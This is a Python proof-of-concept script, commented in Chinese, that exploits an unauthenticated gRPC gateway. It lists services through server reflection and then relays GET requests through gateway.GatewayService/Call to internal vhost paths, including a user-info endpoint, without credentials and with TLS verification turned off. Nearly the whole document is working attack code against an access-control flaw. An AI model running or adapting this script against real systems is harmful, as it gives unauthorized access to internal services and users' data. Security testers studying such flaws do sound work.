#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
未鉴权 gRPC 网关 -> 内网 HTTP 中继（gateway.GatewayService/Call）

用法:
  pip install h2
  python3 grpc_gateway_unauth.py <grpc_host> [port]
"""
import sys, ssl, socket, struct
import h2.connection, h2.config, h2.events

HOST = sys.argv[1] if len(sys.argv) > 1 else "grpc.example.com"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 and sys.argv[2].isdigit() else 443
SNI = HOST
AUTH = "%s:%d" % (HOST, PORT)


# ---------- 最小 protobuf 编码 ----------
def varint(n):
    out = b""
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            out += bytes([b | 0x80])
        else:
            out += bytes([b])
            return out


def tag(field, wire):
    return varint((field << 3) | wire)


def pb_str(field, val):
    b = val.encode() if isinstance(val, str) else val
    return tag(field, 2) + varint(len(b)) + b


def pb_map(field, k, v):
    entry = pb_str(1, k) + pb_str(2, v)
    return tag(field, 2) + varint(len(entry)) + entry


def build_call(path, method="GET", headers=None, query=None, body=""):
    """gateway.Request{1:path 2:method 3:headers map 4:query_params map 5:body}"""
    p = pb_str(1, path) + pb_str(2, method)
    for k, v in (headers or {}).items():
        p += pb_map(3, k, v)
    for k, v in (query or {}).items():
        p += pb_map(4, k, v)
    if body:
        p += pb_str(5, body)
    return p


# ---------- 最小 protobuf 解码 ----------
def read_varint(buf, i):
    shift = 0
    val = 0
    while True:
        b = buf[i]
        i += 1
        val |= (b & 0x7F) << shift
        if not b & 0x80:
            return val, i
        shift += 7


def parse_fields(buf):
    i = 0
    out = []
    while i < len(buf):
        key, i = read_varint(buf, i)
        field, wire = key >> 3, key & 7
        if wire == 0:
            v, i = read_varint(buf, i)
        elif wire == 2:
            ln, i = read_varint(buf, i)
            v = buf[i:i + ln]
            i += ln
        elif wire == 5:
            v = buf[i:i + 4]
            i += 4
        elif wire == 1:
            v = buf[i:i + 8]
            i += 8
        else:
            break
        out.append((field, wire, v))
    return out


def parse_common_response(buf):
    """CommonResponse{1:code 2:msg 3:data}"""
    d = {}
    for f, w, v in parse_fields(buf):
        if w == 2:
            v = v.decode("utf-8", "replace")
        d[f] = v
    return d


# ---------- h2 单次请求 ----------
def h2_post(path, payload, timeout=15):
    cfg = h2.config.H2Configuration(client_side=True, header_encoding="utf-8")
    conn = h2.connection.H2Connection(config=cfg)
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    sock = socket.create_connection((HOST, PORT), timeout)
    tls = ctx.wrap_socket(sock, server_hostname=SNI, alpn_protocols=["h2"])
    if tls.selected_alpn_protocol() != "h2":
        raise RuntimeError("ALPN 未协商到 h2: %r" % tls.selected_alpn_protocol())
    conn.initiate_connection()
    tls.sendall(conn.data_to_send())
    headers = [
        (":method", "POST"), (":scheme", "https"),
        (":authority", AUTH), (":path", path),
        ("content-type", "application/grpc"),
        ("te", "trailers"), ("grpc-accept-encoding", "identity"),
    ]
    conn.send_headers(1, headers, end_stream=False)
    conn.send_data(1, payload, end_stream=True)
    tls.sendall(conn.data_to_send())
    body = b""
    while True:
        data = tls.recv(65535)
        if not data:
            break
        for ev in conn.receive_data(data):
            if isinstance(ev, h2.events.DataReceived):
                body += ev.data
                conn.acknowledge_received_data(ev.flow_controlled_length, 1)
            if isinstance(ev, h2.events.StreamEnded):
                tls.sendall(conn.data_to_send())
                tls.close()
                return body
        tls.sendall(conn.data_to_send())
    tls.close()
    return body


def grpc_frame(msg):
    return b"\x00" + struct.pack(">I", len(msg)) + msg


def grpc_unframe(body):
    if len(body) < 5:
        return b""
    return body[5:5 + struct.unpack(">I", body[1:5])[0]]


def main():
    # 1) 反射: list_services (ServerReflectionRequest field7, 空串 = "*")
    print("[1] reflection list_services ...")
    r = h2_post("/grpc.reflection.v1alpha.ServerReflection/ServerReflectionInfo",
                grpc_frame(pb_str(7, "")))
    txt = grpc_unframe(r).decode("utf-8", "replace")
    print("    services:", ", ".join(x for x in txt.split("\x00") if x.strip()))

    # 2) 直接打通用转发 RPC（未鉴权，不带 metadata）
    print("[2] unauth Call -> 内网 vhost")
    for path, headers, query in [
        ("/uc/p/gt/init", {"Host": "<INTERNAL_VHOST>"}, {"graphicType": "GEETEST"}),
        ("/uc/u/user/infos", {}, {}),
    ]:
        msg = build_call(path, "GET", headers, query)
        body = h2_post("/gateway.GatewayService/Call", grpc_frame(msg))
        print("    %s ->" % path, parse_common_response(grpc_unframe(body)))


if __name__ == "__main__":
    main()
